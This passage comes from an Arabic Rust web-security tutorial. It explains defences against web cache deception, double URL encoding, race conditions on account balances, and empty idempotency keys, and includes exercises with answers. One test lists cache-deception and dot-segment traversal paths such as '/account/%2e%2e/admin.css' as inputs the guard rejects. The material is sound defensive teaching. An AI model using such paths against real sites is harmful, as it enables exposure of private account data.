بذلك يُغلق حصر `Checkout` داخل وحدة `billing` بحقول خاصة وباني `Checkout::new` أي تزوير مباشر للخصم عبر حرفي بنية، ويُفرَض سقف `50%` على متغيّرَي `AppliedDiscount` معًا مع طرحٍ مُتحقَّق (`checked_sub`) وتوسيع إلى `u128` يمنع الفيضان، بينما يجعل `Option<AppliedDiscount>` تكديس أكثر من قسيمة مستحيلًا بنيويًا.

## لماذا يعمل هكذا ومتى يتوقف؟

- **لماذا ينجح `Web Cache Deception` حتى مع مصادقة صحيحة؟** لأن شبكة التوصيل (`CDN`) تقرر التخزين حسب الامتداد الظاهر (`.css`) بينما يتجاهل الخادم اللاحقة أو يفكّ `%2e` في وقت مختلف؛ فكّ الترميز ورفض المقاطع الفارغة والنقطية (`//` و`.` و`..`) بفشل مغلق (`EmptySegment` و`DotSegment`) قبل الفحص مع `Cache-Control: no-store, private` يُغلق التفاوت.
- **أين يتوقف `AtomicU64` المحلي؟** يحمي نسخة خادم واحدة فقط؛ في النشر الأفقي يجب وضع قفل السباق في قاعدة البيانات (`UPDATE ... WHERE balance >= $1` + `UNIQUE(tenant_id, idempotency_key)`).

## خطأ شائع

> **الخطأ:** فحص الامتداد `.css` قبل فكّ `%2e` ورفض المقاطع الفارغة (`//`) والنقطية (`.` و`..`)، أو إعادة ترميز استعلام عربي بـ `%25`، أو قبول `%+a` في `u8::from_str_radix`، أو قبول مفتاح تكافؤ فارغ `""`.
> **التصحيح:** فكّ الترميز مرة واحدة مع `is_ascii_hexdigit()` وارفض المقاطع الفارغة والنقطية بفشل مغلق (`EmptySegment` و`DotSegment`) قبل قواعد التخزين، واحفظ `UTF-8` العربي نظيفًا بلا ترميز مزدوج، وارفض مفاتيح التكافؤ الفارغة.

## توقّع النتيجة

إذا انطلقت 8 خيوط متزامنة عبر `Barrier` لسحب `40` من رصيد ابتدائي `100` باستخدام `try_debit` (`try_update`)، كم خيطًا سينجح وما الرصيد النهائي؟

```rust
use std::sync::{Arc, Barrier, atomic::{AtomicU64, Ordering::{AcqRel, Acquire}}};
fn try_debit(balance: &AtomicU64, amount: u64) -> bool {
    balance.try_update(AcqRel, Acquire, |current| current.checked_sub(amount)).is_ok()
}
let balance = Arc::new(AtomicU64::new(100));
let barrier = Arc::new(Barrier::new(8));
let handles: Vec<_> = (0..8)
    .map(|_| {
        let shared_balance = Arc::clone(&balance);
        let shared_barrier = Arc::clone(&barrier);
        std::thread::spawn(move || {
            shared_barrier.wait();
            try_debit(&shared_balance, 40)
        })
    })
    .collect();
let winners = handles.into_iter().filter_map(|handle| handle.join().ok()).filter(|&ok| ok).count();
println!("winners={winners}, balance={}", balance.load(Acquire));
```

<details><summary>تحقق من توقعك</summary>

سيطبع دائمًا **`winners=2, balance=20`**؛ لأن كل سحب يُنفَّذ ذرّيًا (`100 -> 60 -> 20`) ثم يفشل `20u64.checked_sub(40)` لجميع الخيوط المتبقية.

</details>

## تحدي

اكتب دالة `normalize_idempotency_key(raw: &str) -> Result<&str, IdempotencyKeyError>` ترفض المفتاح الفارغ أو المؤلف من مسافات أو المتجاوز 64 بايتًا أو الحاوي على محارف تحكم.

<details><summary>الحل المقترح</summary>

```rust
#[derive(Debug, PartialEq, Eq)]
enum IdempotencyKeyError { Invalid }

fn normalize_idempotency_key(raw: &str) -> Result<&str, IdempotencyKeyError> {
    let trimmed = raw.trim();
    if trimmed.is_empty()
        || trimmed.len() > 64
        || trimmed.bytes().any(|byte| byte < 0x20 || byte == 0x7f)
    {
        return Err(IdempotencyKeyError::Invalid);
    }
    Ok(trimmed)
}

assert_eq!(normalize_idempotency_key("  req-42 "), Ok("req-42"));
assert_eq!(normalize_idempotency_key("   "), Err(IdempotencyKeyError::Invalid));
```

رفض المفتاح الفارغ قبل القيد الفريد يمنع تصادم العملاء على مفتاح مشترك.

</details>

## ملحق: التحصين المتقدّم للإنتاج (`canonicalize_cache_key` و`split_quoted_csv`)

### 1. الحارس الإنتاجي لمفتاح الذاكرة المخبأة (`canonicalize_cache_key`)

نفوّض صدّ خداع التخزين المؤقت والترميز المزدوج (`%252e`/`%2e`) ورفض المقاطع الفارغة والنقطية في المسار وتطبيع الاستعلام إلى [`canonicalize_cache_key`](../examples/level-06-web-security/src/protocol/cache.rs):

```rust
// [خارجي: يتطلب level_06_web_security]
use level_06_web_security::protocol::{CacheKeyPolicy, CacheKeyRequest, canonicalize_cache_key};

#[test]
fn cache_key_rejects_deception_and_double_encoding() {
    let policy = CacheKeyPolicy::untrusted_edge(&[], &["/account"]);
    let make_req = |path| CacheKeyRequest {
        method: "GET", scheme: "https", canonical_host: "app.example.com",
        path, query: None, body_len: 0, headers: &[],
    };
    let bad_paths = [
        "/account/x.css", "/account/x%2ecss",
        "/account/%2e%2e/admin.css", "/account/%252e/x.css",
    ];
    for bad in bad_paths {
        assert!(canonicalize_cache_key(&make_req(bad), &policy).is_err());
    }
    assert!(canonicalize_cache_key(&make_req("/accountant/logo.css"), &policy).is_ok());
}
```

يُثبت هذا الاختبار أن الحارس المرجعي يفكّ الترميز ويرفض المقاطع الفارغة والنقطية (`//` و`.` و`..`) بفشل مغلق قبل فحص الامتدادات الثابتة، فيرفض `/account/x%2ecss` و`/account/%2e%2e/admin.css`، كما يرفض الترميز المزدوج `%252e` قبل أي مقارنة نصية، مع الإبقاء على `/accountant/logo.css` مسموحًا لعدم انتمائه إلى مقطع `/account/`، مطابِقًا بذلك قواعد صلب الدرس.

### 2. تحليل التوجيهات المقتبسة (`Quoted-String`) في `Cache-Control` و`Vary`

الفاصلة داخل سلسلة مقتبسة مثل `no-cache="X-Foo, no-store"` جزء من القيمة وليست فاصلًا بين توجيهين، لذلك يتتبّع `split_quoted_csv` حالتَي `in_quotes` و`escaped` ويرفض البايتات خارج نطاق `ASCII` والاقتباس غير المغلق:

```rust
#[derive(Debug, PartialEq, Eq)]
enum CacheControlParseError {
    InvalidByte,
    EmptyDirective,
    UnterminatedQuote,
}

fn split_quoted_csv(raw_header: &str) -> Result<Vec<String>, CacheControlParseError> {
    let bad = |byte: u8| !byte.is_ascii() || (byte < 0x20 && byte != b'\t') || byte == 0x7f;
    if raw_header.bytes().any(bad) {
        return Err(CacheControlParseError::InvalidByte);
    }
    let mut directives = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;
    let mut escaped = false;
    for byte in raw_header.bytes().chain([b',']) {
        if byte == b',' && !in_quotes && !escaped {
            let item = std::mem::take(&mut current).trim().to_string();
            if item.is_empty() {
                return Err(CacheControlParseError::EmptyDirective);
            }
            directives.push(item);
        } else if escaped {
            current.push(char::from(byte));
            escaped = false;
        } else if in_quotes && byte == b'\\' {
            escaped = true;
        } else {
            in_quotes ^= byte == b'"';
            current.push(char::from(byte));
        }
    }
    if in_quotes || escaped {
        return Err(CacheControlParseError::UnterminatedQuote);
    }
    Ok(directives)
}
let parsed = split_quoted_csv(r#"no-cache="X-Foo, no-store", private"#).unwrap();
assert_eq!(parsed, vec![r#"no-cache="X-Foo, no-store""#, "private"]);
let bad_cc = split_quoted_csv(r#"no-cache="unterminated"#);
assert_eq!(bad_cc, Err(CacheControlParseError::UnterminatedQuote));
```

بفضل تتبّع حالتَي الاقتباس والهروب، لا تنخدع البوابة بتوجيهات `no-store` المهرَّبة داخل سلسلة مقتبسة.

### 3. تدافع الذاكرة المخبأة (`Cache Stampede`) وبنية وحدات التخزين في الحزمة المرجعية

- **تدافع الذاكرة المخبأة (`Cache Stampede`) و`Set-Cookie`:** أغلق التدافع بـ `Singleflight` ومدة بقاء متذبذبة (`Jittered TTL`)، وجرّد `Set-Cookie` من أي استجابة قابلة للتخزين العام مع ضبط `Vary` (`RFC 9110 §12.5.5`).
- **التكافؤ والذرّية الموزّعة:** اربط مفاتيح التكافؤ بقيد `UNIQUE(tenant_id, idempotency_key)` (وراجع مخزن التكافؤ الموحّد في [`idempotency-primitives/src/lib.rs`](../examples/idempotency-primitives/src/lib.rs))، ونفّذ الخصم في استعلام ذرّي واحد: `UPDATE accounts SET balance = balance - $1 WHERE id = $2 AND balance >= $1 RETURNING balance`.
- **تنظيم وحدات التخزين في [`src/protocol.rs`](../examples/level-06-web-security/src/protocol.rs):**
  - [`cache.rs`](../examples/level-06-web-security/src/protocol/cache.rs) (`ProxyTrust` والسقوف `DEFAULT_MAX_CACHE_PATH_BYTES` و`DEFAULT_MAX_CACHE_QUERY_BYTES` و`DEFAULT_MAX_CACHE_QUERY_PAIRS`) مع [`cache/key_format.rs`](../examples/level-06-web-security/src/protocol/cache/key_format.rs) و[`cache/path.rs`](../examples/level-06-web-security/src/protocol/cache/path.rs): تجميع المفتاح والتحقق الصارم من مقاطع المسار بفشل مغلق.
  - [`cache/query.rs`](../examples/level-06-web-security/src/protocol/cache/query.rs) و[`cache/headers.rs`](../examples/level-06-web-security/src/protocol/cache/headers.rs): تطبيع الاستعلام وفحص `CacheVisibility` و`validate_cache_response_headers`؛ كما يعيد [`concurrency.rs`](../examples/level-06-web-security/src/protocol/concurrency.rs) نتيجة الحجز عبر `ReservationOutcome`.

---

- فكّ الترميز النسبي (مع `is_ascii_hexdigit()`) وارفض المقاطع الفارغة (`//`) والنقطية (`.` و`..`) بفشل مغلق (`EmptySegment` و`DotSegment`) **قبل** فحص قواعد `Web Cache Deception`، واحفظ استعلامات `UTF-8`/العربية نظيفة بلا ترميز مزدوج `%25`.
- أغلق **شروط السباق (`Single-Packet Attack`)** بـ `AtomicU64` CAS / التحديثات الذرّية ومفاتيح `Idempotency` غير الفارغة، وسدّ **ثغرات منطق الأعمال** بـ `Typestate` و`NonZeroU32` و`Option<AppliedDiscount>`.

**المصادر:** [PortSwigger Web Cache Poisoning & Deception Labs](https://portswigger.net/web-security/web-cache-poisoning)، [PortSwigger Race Conditions & Single-Packet Attack](https://portswigger.net/web-security/race-conditions)، [RFC 9111 — HTTP Caching](https://datatracker.ietf.org/doc/html/rfc9111)، [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/) | **السابق:** [6.5 هجمات البروتوكولات وتهريب الطلبات (`SSRF`, `DNS Rebinding` & `HTTP Request Smuggling`)](05-protocol-ssrf-and-request-smuggling.md) | **التالي:** [6.5ج هجمات التوجيه وإشعارات الويب وأمن `GraphQL` (`Open Redirect`, `Webhooks` & `GraphQL`)](05c-routing-webhooks-and-graphql-security.md) | **الدليل:** [دليل المستوى](./README.md)
